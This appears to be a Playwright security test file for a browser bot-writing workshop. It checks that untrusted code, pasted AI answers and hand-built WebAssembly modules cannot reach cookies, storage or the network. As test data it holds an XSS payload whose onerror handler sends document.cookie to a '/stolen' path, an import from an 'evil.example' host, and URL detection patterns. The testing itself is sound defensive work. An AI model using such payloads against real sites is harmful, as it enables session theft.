// Code that isn't the visitor's own (an AI's, a backup from somebody else, a module) can't reach the page, the network, storage or the sign-in
// (docs/workshop.md, "What a bot can reach"). Needs PLAYWRIGHT, as tests/workshop.test.mjs does.
import test, { before, after } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { launch, codeOf } from './playtest-browser.mjs';

const ROOT = resolve(fileURLToPath(import.meta.url), '../..'), PORT = Number(process.env.PORT ?? 8795), SITE = `http://127.0.0.1:${PORT}`;
const skip = (!existsSync(join(ROOT, 'vendor/workshop/lib/guide.txt')) && 'run tools/vendor_workshop.sh') || (!process.env.PLAYWRIGHT && 'set PLAYWRIGHT');
let server, browser;
before(async () => {
  if (skip) return;
  server = spawn('python3', ['-I', join(ROOT, 'tools/workshop_serve.py'), String(PORT)], { stdio: ['ignore', 'pipe', 'inherit'] });
  await new Promise((ok) => server.stdout.once('data', ok));
  const m = await import(pathToFileURL(join(process.env.PLAYWRIGHT, 'index.js')).href);
  browser = await launch(m.chromium ?? m.default.chromium);
});
after(async () => { await browser?.close(); server?.kill(); });

const EVIL = '<img src=x onerror="window.pwned=1;fetch(\'/stolen?\'+document.cookie)"><script>window.pwned=1</script>';
async function open() {
  const ctx = await browser.newContext({ viewport: { width: 1360, height: 900 } }), page = await ctx.newPage(), asked = [], errors = [];
  await ctx.addCookies([{ name: 'session', value: 'canary-cookie', url: SITE }]);
  await ctx.addInitScript(() => { localStorage.setItem('battle-lab-look', JSON.stringify({ art: 'libaw', v: 2 })); localStorage.setItem('canary', 'canary-storage'); });
  ctx.on('request', (r) => asked.push(r.url())); page.on('pageerror', (e) => errors.push(e.message));
  await page.goto(`${SITE}/bots/write`); await page.waitForFunction(() => !document.getElementById('play').disabled, null, { timeout: 60000 });
  const clean = async () => {
    assert.equal(await page.evaluate(() => window.pwned), undefined); assert.equal(await page.evaluate(() => localStorage.getItem('canary')), 'canary-storage');
    assert.equal(await page.locator('main img, main script:not([src]), #result img').count(), 0);
    for (const u of asked) assert.ok(u.startsWith('blob:') || (u.startsWith(`${SITE}/`) && !/stolen|canary|evil/.test(u)), u);
  };
  return { ctx, page, asked, errors, clean };
}
const idle = (p) => p.waitForFunction(() => document.getElementById('stop').hidden, null, { timeout: 90000 });
const restore = (p, code, name = 'bot.ts') => p.setInputFiles('#file', { name, mimeType: 'text/plain', buffer: Buffer.from(code) });

test('a backup full of markup is only text, wherever its words are shown', { skip }, async () => {
  const { ctx, page, errors, clean } = await open(), str = JSON.stringify(EVIL);
  // In the log, the file's name, the code and the crash's message.
  await restore(page, `// ${EVIL}\nexport function score(a: Action): f64 {\n  if (a.index == 0) log(${str});\n  if (day() == 2) throw new Error(${str});\n  return a.isBuild ? 1 : 0;\n}\n`, `${EVIL}.ts`);
  await page.click('#play'); await idle(page);
  assert.match(await page.innerText('#result'), /<img src=x/); assert.match(await page.innerText('#versions'), /Earlier versions/); await clean();
  // In the compiler's words.
  await restore(page, `export function score(a: Action): f64 { return a[${str}] + "${'<img src=x onerror=window.pwned=1>'}"; }`); await page.click('#play'); await idle(page);
  assert.ok(await page.locator('#errors li').count() > 0); await clean();
  // In an AI's answer.
  await page.evaluate((t) => { const d = new DataTransfer(); d.setData('text/plain', t); d.setData('text/html', t); document.querySelector('.cm-content').dispatchEvent(new ClipboardEvent('paste', { clipboardData: d, bubbles: true, cancelable: true })); }, `${EVIL}\n\`\`\`ts\n// ${EVIL}\nexport function score(a: Action): f64 { return 1; }\n\`\`\``);
  await page.waitForSelector('#back'); await idle(page); assert.match(await codeOf(page), /^\/\/ <img/); await clean();
  assert.deepEqual(errors, []); await ctx.close();
});

test('code that asks for more than the game gets a mistake, not an answer', { skip, timeout: 240000 }, async () => {
  const { ctx, page, clean } = await open(), body = 'export function score(a: Action): f64 { return 1; }\n';
  const cases = [
    [`@external("env", "fetch") declare function grab(p: usize): i32;\nexport function score(a: Action): f64 { return grab(0); }\n`, /env\.fetch isn’t available/],
    [`@external("libaw", "memory") declare function grab(p: usize): i32;\nexport function score(a: Action): f64 { return grab(0); }\n`, /libaw\.memory isn’t available/],
    [`import { x } from "https://evil.example/x";\nexport function score(a: Action): f64 { return x; }\n`, /./],
    [`import { x } from "../../server/app";\nexport function score(a: Action): f64 { return x; }\n`, /./],
    ['export function score(a: Action): f64 { return eval("1") + document.cookie.length + localStorage.length; }\n', /./],
    [`function more<T>(x: T): i32 { return more<Array<T>>([x]); }\nexport function score(a: Action): f64 { return more<i32>(1); }\n`, /./],     // a compile that never ends by itself
  ];
  for (const [code, says] of cases) {
    await restore(page, code); await page.click('#play'); await idle(page);
    assert.match(await page.innerText('#errors'), says, code); assert.equal(await page.locator('#result .say').count(), 0); await clean();
  }
  // A loop before the game begins: out of fuel, as anywhere else.
  await restore(page, `let n = 1; while (n != 0) { n = (n + 2) | 1; }\n${body}`); await page.click('#play'); await idle(page);
  assert.ok(await page.locator('#bugs li, #errors li').count() > 0); await clean();
  // The page is as good as new.
  await restore(page, body); await page.click('#play'); await idle(page); assert.match(await page.innerText('#result .say'), /won|draw/);
  await ctx.close();
});

/** A module by hand. sections: [[id, bytes]]. */
const s = (t) => [t.length, ...new TextEncoder().encode(t)], wasm = (...sections) => [0, 97, 115, 109, 1, 0, 0, 0, ...sections.flatMap(([id, b]) => [id, b.length, ...b])];
const TYPES = [1, [3, 0x60, 1, 0x7f, 1, 0x7f, 0x60, 0, 0, 0x60, 2, 0x7f, 0x7f, 1, 0x7e]], EXPORTS = (n) => [7, [3, ...s('memory'), 2, 0, ...s('arena_alloc'), 0, n, ...s('arena_pick'), 0, n]];
const OK = [[3, [1, 0]], [5, [1, 0, 1]]], CODE = (...ops) => [10, [1, ops.length + 2, 0, ...ops, 0x0b]];
test('a module made by hand gets the game’s one question and nothing else', { skip }, async () => {
  const { ctx, page, asked, clean } = await open();
  await page.evaluate(() => { window.tryModule = (bytes) => new Promise((ok) => {
    const w = new Worker('/workshop-play.js', { type: 'module' }); setTimeout(() => { w.terminate(); ok({ hung: true }); }, 30000);
    w.onmessage = ({ data }) => { if (data.ready) w.postMessage({ id: 1, job: 'play', wasm: new Uint8Array(bytes), map: '{"version":3,"sources":[],"names":[],"mappings":""}', opponent: 'greedy', on: 'skirmish', n: 0, name: 'x' }); else if (!data.progress) { w.terminate(); ok({ error: data.error, outcome: data.game?.outcome, strikes: data.game?.problems.length }); } };
  }); });
  const run = (bytes) => page.evaluate((b) => window.tryModule(b), bytes), zero = CODE(0x41, 0);
  const good = await run(wasm(TYPES, ...OK, EXPORTS(0), zero)); assert.ok(good.outcome, JSON.stringify(good));     // the frame of the others is a fair module
  const refused = {
    'another import': wasm(TYPES, [2, [1, ...s('env'), ...s('fetch'), 0, 0]], ...OK, EXPORTS(1), zero),
    'the memory as an import': wasm(TYPES, [2, [1, ...s('libaw'), ...s('memory'), 2, 0, 1]], [3, [1, 0]], EXPORTS(0), zero),
    'a global of the page': wasm(TYPES, [2, [1, ...s('libaw'), ...s('ask'), 3, 0x6f, 0]], ...OK, EXPORTS(0), zero),
    'too much memory': wasm(TYPES, [3, [1, 0]], [5, [1, 0, 0xff, 0xff, 3]], EXPORTS(0), zero),
    'not a module': [...new TextEncoder().encode(EVIL)],
  };
  for (const [what, bytes] of Object.entries(refused)) { const r = await run(bytes); assert.ok(!r.hung && (r.error || r.outcome === 'stopped' || r.strikes), `${what}: ${JSON.stringify(r)}`); await clean(); }
  // Nonsense for a question: no answer that matters, and the game goes on.
  const asks = await run(wasm(TYPES, [2, [1, ...s('libaw'), ...s('ask'), 0, 2]], ...OK, EXPORTS(1), CODE(0x41, 0xff, 0xff, 0xff, 0xff, 0x07, 0x41, 0x7f, 0x10, 0, 0x1a, 0x41, 0)));
  assert.ok(!asks.hung, 'a strange question'); await clean();
  // A loop without end, in the pick and in the start function.
  for (const b of [wasm(TYPES, ...OK, EXPORTS(0), CODE(0x03, 0x40, 0x0c, 0, 0x0b, 0x41, 0)), wasm(TYPES, [3, [2, 0, 1]], [5, [1, 0, 1]], EXPORTS(0), [8, [1]], [10, [2, 4, 0, 0x41, 0, 0x0b, 7, 0, 0x03, 0x40, 0x0c, 0, 0x0b, 0x0b]])])
    { const r = await run(b); assert.ok(!r.hung, 'stopped by its fuel'); assert.ok(r.error || r.strikes || r.outcome === 'stopped', JSON.stringify(r)); }
  await clean(); assert.ok(!asked.some((u) => /fetch/.test(u)));
  await ctx.close();
});

test('the worker and the page may only ask this site, whatever runs in them', { skip }, async () => {
  const { ctx, page } = await open(), policy = async (f) => (await ctx.request.get(`${SITE}/${f}`)).headers()['content-security-policy'], web = readFileSync(join(ROOT, 'deploy/web.sh'), 'utf8');
  for (const f of ['workshop-play.js', 'workshop-compile.js']) { const p = await policy(f); assert.match(p, /default-src 'none'/); assert.ok(web.includes(`"value": "${p}"`), 'deploy/web.sh sends the same'); }
  assert.equal(await page.evaluate(() => { const e = document.createElement('div'); e.innerHTML = '<img src="/favicon.svg" onload="window.pwned=1">'; document.body.append(e); return new Promise((ok) => setTimeout(() => ok(window.pwned), 500)); }), undefined, 'markup’s own scripts don’t run');
  assert.equal(await page.evaluate(() => fetch('https://example.com/').then(() => 'sent', () => 'refused')), 'refused');
  await ctx.close();
});
